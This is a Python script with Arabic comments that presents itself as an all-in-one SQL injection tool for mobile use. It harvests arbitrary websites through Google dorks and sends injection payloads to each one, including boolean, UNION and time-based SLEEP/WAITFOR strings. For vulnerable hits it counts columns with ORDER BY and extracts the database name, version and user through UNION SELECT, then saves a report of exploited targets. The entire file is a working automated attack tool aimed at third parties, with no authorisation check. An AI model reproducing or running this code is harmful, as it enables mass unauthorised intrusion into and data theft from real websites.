#!/usr/bin/env python3
# غزغز - SQLi Tool All-in-One
# أداة شاملة للبحث عن أهداف مصابة بثغرات SQL Injection، مسحها، واستغلالها
# متوافقة مع Pydroid 3 (تفاعلية إذا لم توجد وسيطات سطر الأوامر)

import requests
import urllib.parse
import re
import sys
import time
import json
from concurrent.futures import ThreadPoolExecutor, as_completed
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse


class GoogleDorker:
    """البحث عن أهداف محتملة عبر Google Dorks"""

    def __init__(self, timeout=10):
        self.timeout = timeout
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Linux; Android 10; Mobile) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36'
        })

    def search(self, dork, pages=1):
        results = []
        for page in range(pages):
            start = page * 10
            url = f"https://www.google.com/search?q={urllib.parse.quote(dork)}&num=10&start={start}"
            try:
                resp = self.session.get(url, timeout=self.timeout)
                links = re.findall(r'href="/url\?q=(https?://[^&]+)&', resp.text)
                for link in links:
                    if link not in results:
                        results.append(link)
            except requests.RequestException:
                pass
            time.sleep(1)
        return results

    def get_default_dorks(self):
        return [
            "inurl:id=",
            "inurl:cat=",
            "inurl:page=",
            "inurl:item=",
            "inurl:product=",
            "inurl:news.php?id=",
            "inurl:gallery.php?id=",
            "inurl:article.php?id=",
            "inurl:download.php?id=",
            "inurl:view.php?id=",
            "inurl:index.php?id=",
            "inurl:show.php?id=",
            "inurl:detail.php?id=",
            "inurl:product.php?id=",
            "inurl:category.php?id=",
        ]


class SQLiScanner:
    """مسح الأهداف للكشف عن ثغرات SQL Injection"""

    def __init__(self, timeout=10, threads=10):
        self.timeout = timeout
        self.threads = threads
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Linux; Android 10; Mobile) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36'
        })
        self.vulnerable = []

        self.error_patterns = [
            r"SQL syntax.*MySQL",
            r"Warning.*mysql_.*",
            r"valid MySQL result",
            r"MySqlClient\.",
            r"PostgreSQL.*ERROR",
            r"Warning.*\Wpg_.*",
            r"valid PostgreSQL result",
            r"Npgsql\.",
            r"Driver.*SQL [Ss]erver",
            r"OLE DB.*SQL Server",
            r"(\W|\A)SQL Server.*Driver",
            r"Warning.*mssql_.*",
            r"(\W|\A)SQL Server.*[0-9a-fA-F]{8}",
            r"Exception.*\WSystem\.Data\.SqlClient\.",
            r"Exception.*\WSystem\.Data\.OleDb\.",
            r"Microsoft Access Driver",
            r"JET Database Engine",
            r"Access Database Engine",
            r"ORA-\d{5}",
            r"Oracle error",
            r"Warning.*\Woci_.*",
            r"Warning.*\Wora_.*",
            r"SQLite/JDBCDriver",
            r"SQLite.Exception",
            r"System.Data.SQLite.SQLiteException",
            r"Warning.*sqlite_.*",
            r"Warning.*SQLite3::",
            r"\[SQLITE_ERROR\]",
            r"syntax error",
            r"unclosed quotation mark",
            r"quoted string not properly terminated",
        ]

        self.test_payloads = [
            "'",
            "\"",
            "' OR '1'='1",
            "\" OR \"1\"=\"1",
            "' OR 1=1 --",
            "\" OR 1=1 --",
            "' OR 1=1 #",
            "1' AND 1=2 UNION SELECT 1,2,3--",
            "1' AND 1=1 UNION SELECT 1,2,3--",
            "' OR SLEEP(5)--",
            "'; WAITFOR DELAY '0:0:5'--",
        ]

    def test_url(self, url):
        parsed = urlparse(url)
        params = parse_qs(parsed.query)

        if not params:
            return None

        findings = []

        with ThreadPoolExecutor(max_workers=self.threads) as executor:
            futures = []
            for param in params:
                for payload in self.test_payloads:
                    futures.append(executor.submit(self._inject, url, param, payload))

            for future in as_completed(futures):
                result = future.result()
                if result:
                    findings.append(result)

        return findings if findings else None

    def _inject(self, url, param, payload):
        parsed = urlparse(url)
        params = parse_qs(parsed.query)
        original = params.get(param, [''])[0]
        params[param] = [original + payload]
        new_query = urlencode(params, doseq=True)
        test_url = urlunparse((
            parsed.scheme, parsed.netloc, parsed.path,
            parsed.params, new_query, parsed.fragment
        ))

        try:
            start = time.time()
            resp = self.session.get(test_url, timeout=self.timeout)
            elapsed = time.time() - start

            for pattern in self.error_patterns:
                if re.search(pattern, resp.text, re.IGNORECASE):
                    return {
                        'url': test_url,
                        'param': param,
                        'payload': payload,
                        'type': 'error-based',
                        'evidence': pattern,
                        'status': resp.status_code,
                        'length': len(resp.text)
                    }

            if elapsed > 4.0:
                return {
                    'url': test_url,
                    'param': param,
                    'payload': payload,
                    'type': 'time-based',
                    'evidence': f'delay {elapsed:.2f}s',
                    'status': resp.status_code,
                    'length': len(resp.text)
                }

        except requests.RequestException:
            pass
        return None


class SQLiExploiter:
    """استغلال ثغرات SQL Injection لاستخراج البيانات"""

    def __init__(self, timeout=10):
        self.timeout = timeout
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Linux; Android 10; Mobile) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36'
        })

    def get_column_count(self, url, param, max_cols=20):
        """تحديد عدد الأعمدة عبر ORDER BY"""
        parsed = urlparse(url)
        params = parse_qs(parsed.query)

        for i in range(1, max_cols + 1):
            payload = f"' ORDER BY {i}--"
            params[param] = [params.get(param, [''])[0] + payload]
            new_query = urlencode(params, doseq=True)
            test_url = urlunparse((
                parsed.scheme, parsed.netloc, parsed.path,
                parsed.params, new_query, parsed.fragment
            ))

            try:
                resp = self.session.get(test_url, timeout=self.timeout)
                if resp.status_code >= 500 or 'error' in resp.text.lower():
                    return i - 1
            except requests.RequestException:
                pass
        return None

    def union_extract(self, url, param, columns):
        """استخراج البيانات عبر UNION-based SQLi"""
        parsed = urlparse(url)
        params = parse_qs(parsed.query)

        nulls = ','.join(['NULL'] * columns)
        test_payload = f"' UNION SELECT {nulls}--"

        params[param] = [params.get(param, [''])[0] + test_payload]
        new_query = urlencode(params, doseq=True)
        test_url = urlunparse((
            parsed.scheme, parsed.netloc, parsed.path,
            parsed.params, new_query, parsed.fragment
        ))

        try:
            resp = self.session.get(test_url, timeout=self.timeout)
            return {
                'url': test_url,
                'payload': test_payload,
                'status': resp.status_code,
                'length': len(resp.text),
                'response_snippet': resp.text[:500]
            }
        except requests.RequestException as e:
            return {'error': str(e)}

    def dump_database(self, url, param, columns):
        """محاولة استخراج اسم قاعدة البيانات والإصدار والمستخدم"""
        parsed = urlparse(url)
        params = parse_qs(parsed.query)

        payloads = {
            'database': f"' UNION SELECT {','.join(['NULL']*columns)},database()--",
            'version': f"' UNION SELECT {','.join(['NULL']*columns)},@@version--",
            'user': f"' UNION SELECT {','.join(['NULL']*columns)},user()--",
        }

        results = {}
        for name, payload in payloads.items():
            params[param] = [params.get(param, [''])[0] + payload]
            new_query = urlencode(params, doseq=True)
            test_url = urlunparse((
                parsed.scheme, parsed.netloc, parsed.path,
                parsed.params, new_query, parsed.fragment
            ))

            try:
                resp = self.session.get(test_url, timeout=self.timeout)
                results[name] = {
                    'url': test_url,
                    'payload': payload,
                    'status': resp.status_code,
                    'length': len(resp.text),
                    'snippet': resp.text[:300]
                }
            except requests.RequestException as e:
                results[name] = {'error': str(e)}

        return results


class Reporter:
    """حفظ التقارير"""

    def __init__(self, filename="sqli_tool_report.json"):
        self.filename = filename
        self.data = {
            'targets_found': [],
            'vulnerable': [],
            'exploited': []
        }

    def add_target(self, url):
        self.data['targets_found'].append(url)

    def add_vulnerable(self, finding):
        self.data['vulnerable'].append(finding)

    def add_exploited(self, result):
        self.data['exploited'].append(result)

    def save(self):
        with open(self.filename, 'w', encoding='utf-8') as f:
            json.dump(self.data, f, indent=2, ensure_ascii=False)
        print(f"[+] تم حفظ التقرير في: {self.filename}")


def main():
    # دعم Pydroid 3: إذا لم توجد وسيطات، اطلب من المستخدم تفاعلياً
    if len(sys.argv) >= 2:
        dork = sys.argv[1]
        pages = int(sys.argv[2]) if len(sys.argv) > 2 else 1
    else:
        print("--- غزغز - SQLi Tool All-in-One ---")
        dork = input("أدخل دورك البحث (مثال: inurl:id=): ").strip()
        if not dork:
            dork = "inurl:id="
        pages_input = input("عدد الصفحات (افتراضي 1): ").strip()
        pages = int(pages_input) if pages_input.isdigit() else 1

    reporter = Reporter()
    dorker = GoogleDorker()
    scanner = SQLiScanner()
    exploiter = SQLiExploiter()

    print(f"[+] البحث عن أهداف باستخدام الدورك: {dork}")
    targets = dorker.search(dork, pages=pages)
    print(f"[+] تم العثور على {len(targets)} هدف محتمل")

    for target in targets:
        reporter.add_target(target)
        print(f"[*] فحص: {target}")
        findings = scanner.test_url(target)
        if findings:
            for f in findings:
                print(f"[!] ثغرة مكتشفة: {f['url']} | النوع: {f['type']} | المعلمة: {f['param']}")
                reporter.add_vulnerable(f)

                cols = exploiter.get_column_count(f['url'], f['param'])
                if cols:
                    print(f"    [+] عدد الأعمدة: {cols}")
                    union_result = exploiter.union_extract(f['url'], f['param'], cols)
                    reporter.add_exploited(union_result)

                    dump_result = exploiter.dump_database(f['url'], f['param'], cols)
                    reporter.add_exploited(dump_result)
        else:
            print(f"[-] لا توجد ثغرة واضحة في: {target}")

    reporter.save()
    print("[+] اكتمل البحث والاستغلال")


if __name__ == "__main__":
    main()